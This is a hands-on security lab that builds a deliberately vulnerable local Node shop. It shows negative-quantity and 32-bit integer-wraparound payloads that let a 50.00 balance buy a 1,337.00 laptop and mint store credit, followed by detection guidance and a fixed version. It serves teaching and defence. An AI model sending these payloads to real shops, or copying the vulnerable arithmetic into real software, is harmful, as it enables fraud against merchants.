# Lab: Business Logic Negative Quantity

Buy a 1,337.00 laptop with 50.00 of store credit — first by putting a negative quantity in the cart, then by choosing a quantity large enough to wrap a signed 32-bit integer and turn the order total negative.

> [!warning] Authorized use only
> Run this only against the disposable shop described below, bound to `127.0.0.1`. Nothing here
> touches a payment processor, and nothing should: testing quantity handling against a live commerce
> platform moves real money and real stock, and is out of scope on almost every engagement unless the
> scope document names the endpoint explicitly.

**Module:** Business Logic and Race Conditions · **Target:** self-hosted Node shop (`shop.js`, written below) · **Difficulty:** Intermediate · **Time:** ~60 min · **OWASP:** A04:2021

> [!important] Evidence provenance
> Every request, response and arithmetic result in this note was **captured on the authoring host**
> with **Node v24.18.0** and `curl 8.20.0` against the `shop.js` printed below. The 32-bit wrap is
> genuine ECMAScript `ToInt32` behaviour produced by the `| 0` operator in a real Node runtime, not a
> simulation. **Burp Suite is not installed here**; the walkthrough uses `curl`, which is in any case
> the right tool for a lab whose payloads are single JSON numbers.

---

## Objective

By the end you will have placed two orders you could not afford and finished with more store credit
than you started with, using nothing but the `qty` field. The concrete artefacts are an order whose
`total` is `-2146326387` and a resulting balance of `2146331387` — a 50.00 account holding 21.4
million — plus an earlier order that took delivery of the laptop for 37.00.

You will also produce a small table of exactly how the quantity parser treats nine different inputs,
which is the artefact that actually persuades a developer.

---

## Prerequisites

Knowledge:

- [[Business-Logic-Vulnerabilities]] — why these bugs are invisible to scanners.
- [[Numeric-and-Currency-Abuse]] — the vulnerability class this lab instantiates, and the rest of its family.
- [[Business-Logic-Flaw-Taxonomy]] — where quantity abuse sits among the other logic-flaw shapes.
- Enough JavaScript to read `parseInt` and the `|` operator. No prior knowledge of `ToInt32` is
  assumed; step 4 derives it.

Tooling:

- `node`. Verified on **v24.18.0**. No packages — the shop is `node:http` only.
- `curl` and `python3`.
- **Burp Suite is not installed on the authoring host.** Its Repeater is the usual tool for this
  class, and `curl -d '{"qty":-130}'` is the same thing. If you use Burp, the relevant tab is
  Repeater, not Scanner: no automated scanner reliably finds this, because "quantity −130" is a
  perfectly valid HTTP request that returns 200.

---

## Environment Setup

### 1. Ports

```bash
ss -tlnp | grep -E ':(5104|5105)\b' || echo 'ports 5104 and 5105 are free'
mkdir -p ~/labs/awast && cd ~/labs/awast
```

`5104` runs the vulnerable shop, `5105` the fixed one, so you can attack both without restarting.

### 2. The vulnerable shop

Save as `shop.js`. Three flaws are marked; all three are things real code does.

```javascript
#!/usr/bin/env node
// Deliberately vulnerable shop. Authorised lab use only.
const http = require('node:http');

const CATALOGUE = {                       // prices in whole cents
  'TSHIRT':  { name: 'Acme T-shirt',        price:   1999 },
  'LAPTOP':  { name: 'Acme Developer Laptop', price: 133700 },
  'GIFT10':  { name: 'Gift card (10.00)',   price:   1000 },
};
const START_BALANCE = 5000;               // 50.00 in store credit
let state = { balance: START_BALANCE, cart: [], orders: [] };

const send = (res, code, obj) => {
  const body = JSON.stringify(obj);
  res.writeHead(code, { 'Content-Type': 'application/json',
                        'Content-Length': Buffer.byteLength(body) });
  res.end(body);
};

const readBody = (req) => new Promise(r => {
  let b = ''; req.on('data', c => b += c); req.on('end', () => { try { r(JSON.parse(b || '{}')); } catch { r({}); } });
});

const srv = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://127.0.0.1');

  if (url.pathname === '/catalogue')  return send(res, 200, CATALOGUE);
  if (url.pathname === '/cart')       return send(res, 200, state);

  if (url.pathname === '/cart/add' && req.method === 'POST') {
    const b = await readBody(req);
    const item = CATALOGUE[b.sku];
    if (!item) return send(res, 404, { error: 'unknown sku' });
    // VULN 1: quantity is never checked for a sane lower bound.
    const qty = parseInt(b.qty, 10);
    if (Number.isNaN(qty)) return send(res, 400, { error: 'qty must be a number' });
    // VULN 2: `| 0` is ECMAScript ToInt32 — a real signed 32-bit truncation.
    const line = (item.price * qty) | 0;
    state.cart.push({ sku: b.sku, name: item.name, price: item.price, qty, line });
    return send(res, 200, { added: b.sku, qty, line, cart: state.cart });
  }

  if (url.pathname === '/checkout' && req.method === 'POST') {
    const total = state.cart.reduce((a, l) => (a + l.line) | 0, 0);
    // VULN 3: the guard only tests the upper bound.
    if (total > state.balance) return send(res, 402, { error: 'insufficient credit', total, balance: state.balance });
    state.balance = (state.balance - total) | 0;
    const order = { id: state.orders.length + 1, lines: state.cart, total };
    state.orders.push(order); state.cart = [];
    return send(res, 200, { status: 'order placed', order, balance: state.balance });
  }

  if (url.pathname === '/reset' && req.method === 'POST') {
    state = { balance: START_BALANCE, cart: [], orders: [] };
    return send(res, 200, { status: 'reset', balance: state.balance });
  }
  send(res, 404, { error: 'not found' });
});
srv.listen(5104, '127.0.0.1', () => console.log('shop listening on 127.0.0.1:5104'));
```

> [!note] Why the shop is written in JavaScript
> Python integers are arbitrary precision, so a pure-Python shop **cannot** overflow — you would have
> to fake it. JavaScript's `|` operator applies the ECMAScript **ToInt32** abstract operation, which is
> a real signed 32-bit truncation in a real runtime, and `x | 0` is a widely used idiom for "make this
> an integer". So the wrap in step 4 is genuine, not modelled. The same wrap occurs naturally in Java
> or C# `int`, in Go `int32`, in C `int`, and in any database column typed `INT` rather than `BIGINT`.

```bash
node shop.js > shop.log 2>&1 &
sleep 2
curl -s http://127.0.0.1:5104/cart; echo
```

```text
{"balance":5000,"cart":[],"orders":[]}
```

Shorthand used throughout:

```bash
J='Content-Type: application/json'
add(){ curl -s -X POST http://127.0.0.1:5104/cart/add -H "$J" -d "$1"; echo; }
buy(){ curl -s -X POST http://127.0.0.1:5104/checkout -H "$J"; echo; }
reset(){ curl -s -X POST http://127.0.0.1:5104/reset -H "$J" > /dev/null; }
```

---

## Walkthrough

### 1. Baseline: what the shop is supposed to do

```http
POST /cart/add HTTP/1.1
Host: 127.0.0.1:5104
Content-Type: application/json

{"sku":"TSHIRT","qty":2}
```

```bash
add '{"sku":"TSHIRT","qty":2}'
buy
```

```text
{"added":"TSHIRT","qty":2,"line":3998,"cart":[{"sku":"TSHIRT","name":"Acme T-shirt","price":1999,"qty":2,"line":3998}]}
{"status":"order placed","order":{"id":1,"lines":[{"sku":"TSHIRT","name":"Acme T-shirt","price":1999,"qty":2,"line":3998}],"total":3998},"balance":1002}
```

Two shirts at 19.99 is 39.98, leaving 10.02 of the original 50.00. Correct.

### 2. Establish the control

The laptop is 1,337.00 and you have 50.00. The guard should stop you, and it does:

```bash
reset
add '{"sku":"LAPTOP","qty":1}' > /dev/null
buy
```

```text
{"error":"insufficient credit","total":133700,"balance":5000}
```

**Never skip this step.** A negative-quantity finding is only a finding if the honest path is
genuinely refused; otherwise you have found a free shop, not a logic flaw.

### 3. Negative quantity

Nothing in `/cart/add` requires `qty` to be positive, and `price × qty` is signed. A negative line
total is a *credit* the checkout arithmetic happily accepts:

```http
POST /cart/add HTTP/1.1
Host: 127.0.0.1:5104
Content-Type: application/json

{"sku":"GIFT10","qty":-130}
```

```bash
reset
add '{"sku":"LAPTOP","qty":1}' > /dev/null
add '{"sku":"GIFT10","qty":-130}'
buy
```

```text
{"added":"GIFT10","qty":-130,"line":-130000,"cart":[...]}
{"status":"order placed","order":{"id":1,"lines":[{"sku":"LAPTOP","name":"Acme Developer Laptop","price":133700,"qty":1,"line":133700},{"sku":"GIFT10","name":"Gift card (10.00)","price":1000,"qty":-130,"line":-130000}],"total":3700},"balance":1300}
```

The laptop is on the order. The total charged was **3700** — 37.00 — because a line of −1,300.00
offset it. Your balance went from 50.00 to 13.00 and the warehouse has a shipping instruction for one
laptop.

That is already the finding, but push once more. Drop the laptop and submit a negative line on its
own:

```bash
reset
add '{"sku":"GIFT10","qty":-100000}' > /dev/null
buy
```

```text
{"status":"order placed","order":{"id":1,"lines":[{"sku":"GIFT10","name":"Gift card (10.00)","price":1000,"qty":-100000,"line":-100000000}],"total":-100000000},"balance":100005000}
```

A total of **−1,000,000.00**, and `balance = balance − total` therefore *added* a million dollars of
store credit. In a real system that subtraction is a refund to a payment method, which is how this
class of bug becomes a chargeback problem rather than an inventory one.

The reason is `VULN 3`, and it is one character wide:

```javascript
if (total > state.balance) return send(res, 402, { error: 'insufficient credit', … });
```

The guard tests only the upper bound. `−100000000 > 5000` is false, so the order proceeds.

### 4. Signed 32-bit wraparound

Now assume the developer has fixed the obvious thing — `if (qty < 1) reject` — and you can only send
positive quantities. The arithmetic is still 32-bit.

ECMAScript's `ToInt32` takes the value modulo 2³², then interprets the result as a two's-complement
signed integer. So any product at or above 2³¹ (2147483648) comes back **negative**. Pick a quantity
that crosses it:

```bash
python3 -c "p=1999*1074791; print('product      :',p); print('2**31-1      :',2**31-1); print('ToInt32      :',p-2**32 if p>=2**31 else p)"
```

```text
product      : 2148507209
2**31-1      : 2147483647
ToInt32      : -2146460087
```

Now do it through the shop, with the laptop in the cart:

```bash
reset
add '{"sku":"LAPTOP","qty":1}' > /dev/null
add '{"sku":"TSHIRT","qty":1074791}'
buy
```

```text
{"added":"TSHIRT","qty":1074791,"line":-2146460087,"cart":[...]}
{"status":"order placed","order":{"id":1,"lines":[{"sku":"LAPTOP","name":"Acme Developer Laptop","price":133700,"qty":1,"line":133700},{"sku":"TSHIRT","name":"Acme T-shirt","price":1999,"qty":1074791,"line":-2146460087}],"total":-2146326387},"balance":2146331387}
```

Node's `line` is `-2146460087` — identical to the value Python computed by hand, because both are
doing the same two's-complement arithmetic. The order total is **−21,463,263.87** and the balance is
now **21,463,313.87**.

Every quantity here is positive. A `qty < 1` check does not stop this. Neither does a maximum on the
*total*, because the total is negative. The only thing that stops it is either a bound on the
quantity or arithmetic that cannot wrap — which is why the fix does both.

> [!note] Finding the wrap point on a target whose price you know
> The threshold is `ceil(2³¹ / price)`. For a 19.99 item, `ceil(2147483648 / 1999) = 1074279`, and
> the shop confirms the boundary exactly: `qty=1074278` gives `line: 2147481722`, `qty=1074279` gives
> `line: -2147483575`. Any quantity at or above the threshold wraps. If you do not know the price, binary-search the quantity and watch
> for the line total to flip sign — the flip is unmistakable and needs about 31 requests. On a 64-bit
> backend the same technique applies with 2⁶³, though the quantities become implausible enough that
> input validation usually catches them first, which is itself worth reporting.

### 5. Probe the parser

Before writing this up, find out what the quantity field actually accepts. `parseInt` is far more
permissive than developers expect:

```bash
for q in '"3"' '"3.9"' '"3abc"' '"1e3"' '" -4"' '"0x10"' 'true' '[5]' '"1_000"'; do
  printf '%-10s -> ' "$q"
  curl -s -X POST http://127.0.0.1:5104/cart/add -H "$J" -d "{\"sku\":\"TSHIRT\",\"qty\":$q}" \
    | python3 -c 'import sys,json;d=json.load(sys.stdin);print("qty=%s line=%s"%(d.get("qty"),d.get("line")) if "qty" in d else d)'
done
reset
```

```text
"3"        -> qty=3 line=5997
"3.9"      -> qty=3 line=5997
"3abc"     -> qty=3 line=5997
"1e3"      -> qty=1 line=1999
" -4"      -> qty=-4 line=-7996
"0x10"     -> qty=0 line=0
true       -> {'error': 'qty must be a number'}
[5]        -> qty=5 line=9995
"1_000"    -> qty=1 line=1999
```

Read those rows carefully; several are genuinely surprising:

| Input | Parsed as | Why it matters |
| --- | --- | --- |
| `"3.9"` | `3` | Silent truncation. A price-per-unit calculation elsewhere may use `3.9` while the cart uses `3`. |
| `"3abc"` | `3` | `parseInt` stops at the first non-digit instead of rejecting. |
| `"1e3"` | `1` | The customer meant 1000; they get 1. A **client** doing `Number("1e3")` gets 1000 — a client/server disagreement about the same string, which is where [[Client-Enforced-Constraint-Bypass]] findings come from. |
| `" -4"` | `-4` | Leading whitespace is skipped, so a naive `trim()`-then-`startsWith('-')` check misses it. |
| `"0x10"` | `0` | With radix 10, `parseInt` stops at `x`. Omit the radix and you get 16 — a classic. |
| `[5]` | `5` | `parseInt` stringifies its argument: `String([5])` is `"5"`. JSON type confusion, straight through. |
| `"1_000"` | `1` | Numeric separators are valid in JavaScript *source* and meaningless to `parseInt`. |

This table is the deliverable. "Send −1" gets fixed with one `if`; showing seven ways the field
misparses gets the field rewritten.

### 6. Where to look for this shape

| Field | Limit being broken | Impact |
| --- | --- | --- |
| Cart quantity | qty ≥ 1 | Negative line total, as here. |
| Transfer or withdrawal amount | amount > 0 | Reverse-direction transfer — pull funds from another account. |
| Gift-card top-up | amount > 0 | Mint balance. |
| Loyalty-point redemption | points ≤ balance | Negative redemption adds points. |
| Discount percentage | 0 ≤ pct ≤ 100 | A discount above 100% inverts the total. |
| Date range or duration | end > start | Negative rental period, negative pro-rata charge. |
| Pagination `limit`/`offset` | ≥ 0 | Out-of-range reads, or an expensive query. |
| Anything typed `INT` in the database | −2³¹ … 2³¹−1 | Wraparound at a boundary the application never checks. |

The code-review tell is always the same: an arithmetic expression combining an attacker-supplied
number with a trusted one, guarded on one side only. [[Numeric-and-Currency-Abuse]] catalogues the
family; [[Client-Enforced-Constraint-Bypass]] covers the sibling case where the bound exists but only
in the browser.

---

## Expected Result

> [!success] Proof of exploitation
> Starting from a 50.00 balance that correctly refused a 1,337.00 laptop
> (`{"error":"insufficient credit","total":133700,"balance":5000}`), a cart containing
> `{"sku":"LAPTOP","qty":1}` and `{"sku":"GIFT10","qty":-130}` checked out for a total of **3700**
> (37.00), leaving `balance: 1300`. A cart containing only `{"sku":"GIFT10","qty":-100000}` produced
> `total: -100000000` and `balance: 100005000`. With only positive quantities,
> `{"sku":"TSHIRT","qty":1074791}` produced `line: -2146460087` — exactly the ECMAScript ToInt32 of
> 1999 × 1074791 = 2148507209 — giving an order `total` of **-2146326387** and a final balance of
> **2146331387**. After the fix, all three payloads were rejected with 400 and the honest 2-shirt
> order still succeeded.

---

## Detection

Logic flaws produce perfectly well-formed traffic, so the detections all live in the data rather than
in the requests.

| Source | Signal |
| --- | --- |
| Application log / APM | A `qty` outside the plausible range. This is trivially loggable and almost never logged, because nobody expected the field to be interesting. Log the parsed value, not the raw one — the gap between them is the [[Client-Enforced-Constraint-Bypass]] signal. |
| Order records | `total <= 0`, or any line item with `line < 0` that is not a recognised discount SKU. A single SQL predicate catches every exploitation in this lab. |
| Ledger reconciliation | `SUM(orders.total)` against the payment processor's settlement figure. The step-3 attack shows up here even if every log has rotated — and it is the control that catches variants you did not anticipate. |
| Balance telemetry | A store-credit balance that *increases* outside a refund, top-up or promotion event. `balance: 100005000` on an account that has never been topped up is unmissable. |
| Fulfilment | An order shipping physical goods whose total is below cost of goods. Warehouse systems often catch this before finance does. |
| Database constraints | A `CHECK (qty > 0)` violation appearing in error logs is a detection *and* a prevention. |
| WAF | Effectively nothing. `{"qty":-130}` is valid JSON with no signature to match, and blocking a leading `-` in numeric fields breaks legitimate refund flows. |

What a defender would **not** see:

- Any error, anywhere, during exploitation. Every request in steps 3 and 4 returned HTTP 200 with a
  normal body. There is no exception, no 500, no stack trace.
- Anything unusual in request rate, shape, ordering, or headers. Four requests, in the same sequence
  a real customer makes.
- The wrap itself. `line: -2146460087` is only anomalous if something is *looking* at line totals;
  the integer overflow leaves no separate trace in a runtime that wraps silently, which every one of
  them does.

The practical conclusion: for business-logic flaws, **invariant checks on stored data are the
detection**, not request inspection. Write the invariants down — "no order total is negative", "no
balance increases without a matching credit event" — and query them on a schedule.

---

## Remediation

Save as `shop_fixed.js` and run on port 5105:

```javascript
#!/usr/bin/env node
// Fixed shop: validated quantity domain, BigInt money, two-sided guard.
const http = require('node:http');

const CATALOGUE = {
  'TSHIRT': { name: 'Acme T-shirt', price: 1999n, maxPerOrder: 10n },
  'LAPTOP': { name: 'Acme Developer Laptop', price: 133700n, maxPerOrder: 2n },
  'GIFT10': { name: 'Gift card (10.00)', price: 1000n, maxPerOrder: 5n },
};
const START_BALANCE = 5000n;
let state = { balance: START_BALANCE, cart: [], orders: [] };

const send = (res, code, obj) => {
  const body = JSON.stringify(obj, (k, v) => typeof v === 'bigint' ? Number(v) : v);
  res.writeHead(code, { 'Content-Type': 'application/json' }); res.end(body);
};
const readBody = (req) => new Promise(r => { let b = '';
  req.on('data', c => b += c); req.on('end', () => { try { r(JSON.parse(b || '{}')); } catch { r({}); } }); });

// Accept exactly one shape: a JSON number that is a positive safe integer.
function parseQty(raw, max) {
  if (typeof raw !== 'number' || !Number.isSafeInteger(raw))
    return { err: 'qty must be an integer' };
  const q = BigInt(raw);
  if (q < 1n)   return { err: 'qty must be at least 1' };
  if (q > max)  return { err: `qty may not exceed ${max}` };
  return { q };
}

const srv = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://127.0.0.1');
  if (url.pathname === '/cart') return send(res, 200, state);

  if (url.pathname === '/cart/add' && req.method === 'POST') {
    const b = await readBody(req);
    const item = CATALOGUE[b.sku];
    if (!item) return send(res, 404, { error: 'unknown sku' });
    const { q, err } = parseQty(b.qty, item.maxPerOrder);
    if (err) return send(res, 400, { error: err, qty: b.qty });
    const line = item.price * q;                       // BigInt: cannot wrap
    state.cart.push({ sku: b.sku, qty: Number(q), line: Number(line) });
    return send(res, 200, { added: b.sku, qty: Number(q), line: Number(line) });
  }

  if (url.pathname === '/checkout' && req.method === 'POST') {
    const total = state.cart.reduce((a, l) => a + BigInt(l.line), 0n);
    if (total < 0n) return send(res, 400, { error: 'order total is negative', total: Number(total) });
    if (total > state.balance)
      return send(res, 402, { error: 'insufficient credit', total: Number(total), balance: Number(state.balance) });
    state.balance -= total;
    const order = { id: state.orders.length + 1, lines: state.cart, total: Number(total) };
    state.orders.push(order); state.cart = [];
    return send(res, 200, { status: 'order placed', order, balance: Number(state.balance) });
  }
  if (url.pathname === '/reset' && req.method === 'POST') {
    state = { balance: START_BALANCE, cart: [], orders: [] };
    return send(res, 200, { status: 'reset' });
  }
  send(res, 404, { error: 'not found' });
});
srv.listen(5105, '127.0.0.1', () => console.log('fixed shop on 127.0.0.1:5105'));
```

Re-run every payload:

```bash
node shop_fixed.js > shop_fixed.log 2>&1 &
sleep 2
for p in '{"sku":"TSHIRT","qty":2}' '{"sku":"GIFT10","qty":-130}' '{"sku":"TSHIRT","qty":1074791}' \
         '{"sku":"TSHIRT","qty":"3abc"}' '{"sku":"TSHIRT","qty":0}'; do
  printf '%-34s -> ' "$p"
  curl -s -X POST http://127.0.0.1:5105/cart/add -H "$J" -d "$p"; echo
done
curl -s -X POST http://127.0.0.1:5105/checkout -H "$J"; echo
```

```text
{"sku":"TSHIRT","qty":2}           -> {"added":"TSHIRT","qty":2,"line":3998}
{"sku":"GIFT10","qty":-130}        -> {"error":"qty must be at least 1","qty":-130}
{"sku":"TSHIRT","qty":1074791}     -> {"error":"qty may not exceed 10","qty":1074791}
{"sku":"TSHIRT","qty":"3abc"}      -> {"error":"qty must be an integer","qty":"3abc"}
{"sku":"TSHIRT","qty":0}           -> {"error":"qty must be at least 1","qty":0}
{"status":"order placed","order":{"id":1,"lines":[{"sku":"TSHIRT","qty":2,"line":3998}],"total":3998},"balance":1002}
```

Every attack rejected; the legitimate order still works.

Controls in priority order:

1. **Validate the quantity's whole domain at the boundary: type, integrality, minimum, maximum.**
   `typeof raw !== 'number'` rejects `"3abc"`, `[5]` and `true` before `parseInt` ever gets a chance
   to be creative. A minimum of 1 and a per-SKU maximum bound the arithmetic so it cannot approach
   2³¹.
2. **Do money arithmetic in a type that cannot wrap or round.** `BigInt` here; `BIGINT`/`NUMERIC`
   columns, `decimal.Decimal`, `BigDecimal`, or a money library elsewhere. Never `float` — 0.1 + 0.2
   problems in a ledger are a different, equally career-shortening bug.
3. **Guard both sides of every comparison.** `total < 0` is as important as `total > balance`, and it
   is the check whose absence made step 3 work. Assert the *invariant* (a total is non-negative), not
   just the *condition* (the customer can afford it).
4. **Enforce the same constraints in the database**: `CHECK (qty > 0)`, `CHECK (total >= 0)`, and a
   `BIGINT`/`NUMERIC` column type. This survives a second service, a batch job, or an admin tool that
   bypasses the API entirely.
5. **Recompute totals server-side from the catalogue**, never from a client-supplied price or line
   total. This lab already does — but a shop that trusts a submitted `line` value has a simpler and
   worse bug.
6. **Reconcile.** Run the invariant queries from the Detection section on a schedule, so an
   unanticipated variant is caught by data rather than by a customer.

The tempting-but-wrong fix is `if (qty < 0) reject`. It stops step 3 and leaves step 4 completely
intact, and it still accepts `0`, `"3abc"` and `[5]`. The second-most-tempting wrong fix is validating
in the browser: the payloads here never went near a browser. See [[Client-Enforced-Constraint-Bypass]].

---

## Cleanup

```bash
for p in shop.js shop_fixed.js; do pgrep -f "$p" | xargs -r kill; done
rm -f ~/labs/awast/shop.js ~/labs/awast/shop_fixed.js ~/labs/awast/shop.log ~/labs/awast/shop_fixed.log
```

All state is in memory, so stopping the processes discards it; there is no database file to remove.
If you adapted the shop to persist orders, delete that file too — a stored order with
`total: -2146326387` in a shared environment is confusing at best.

---

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `EADDRINUSE` on start | Port 5104/5105 already held | Re-run the `ss` check; change both the `listen()` call and the URLs consistently |
| `{"error":"unknown sku"}` | SKU is case-sensitive | Use `TSHIRT`, `LAPTOP`, `GIFT10` exactly |
| The negative-quantity order is refused | You are talking to port 5105, the fixed build | Point at 5104 |
| `line` stays positive at a large `qty` | Product has not reached 2³¹ yet | Recompute `ceil(2147483648 / price)`; for `TSHIRT` at 1999 it is 1074279 |
| Balance looks wrong between steps | Cart or balance carried over from a previous attempt | `reset` before every scenario — every walkthrough step assumes a clean state |
| `qty` values you send as JSON strings behave oddly | That is step 5, not a bug | Compare against the parser table |
| `curl` reports `Failed to connect` | The backgrounded `node` exited; check `shop.log` | Usually a copy/paste truncation in the source |

---

## References

- **CWE-190**, *Integer Overflow or Wraparound*. <https://cwe.mitre.org/data/definitions/190.html>
- **CWE-1284**, *Improper Validation of Specified Quantity in Input*. <https://cwe.mitre.org/data/definitions/1284.html>
- **CWE-840**, *Business Logic Errors*. <https://cwe.mitre.org/data/definitions/840.html>
- OWASP Web Security Testing Guide, *Test Integrity of Transaction Logs* and *Test for Process Timing* — the business-logic testing chapter (WSTG-BUSL). <https://owasp.org/www-project-web-security-testing-guide/>
- OWASP Top 10:2021, **A04:2021 – Insecure Design**. <https://owasp.org/Top10/A04_2021-Insecure_Design/>
- ECMAScript specification, *ToInt32* — the abstract operation `| 0` performs. <https://tc39.es/ecma262/#sec-toint32>
- MDN, `parseInt()` — the documented behaviour behind every row of the step-5 table. <https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/parseInt>
- MDN, `BigInt` — the arbitrary-precision integer type used in the fix. <https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/BigInt>

---

## Related

- [[Numeric-and-Currency-Abuse]] — the technique note: negative values, overflow, rounding, currency confusion and precision abuse, with the variants this lab does not build.
- [[Business-Logic-Vulnerabilities]] — the category, and why automated scanning does not find any of it.
- [[Business-Logic-Flaw-Taxonomy]] — how quantity abuse relates to flow-order, trust-boundary and limit-overrun flaws.
- [[Client-Enforced-Constraint-Bypass]] — the sibling flaw where a bound exists but only in the browser.
- [[Coupon-and-Discount-Stacking]] — the same arithmetic in the discount engine rather than the cart.
- [[Practical-Labs/Lab-Race-Condition-Limit-Overrun|Lab: Race Condition Limit Overrun]] — the concurrency route to the same outcome, against a check that is actually correct.
- [[Practical-Labs/Lab-Secure-Code-Review-Walkthrough|Lab: Secure Code Review Walkthrough]] — finding this class by reading the guard rather than by probing it.
- [[Practical-Labs/Lab-Template|Lab Template]] — the scaffold this lab follows.
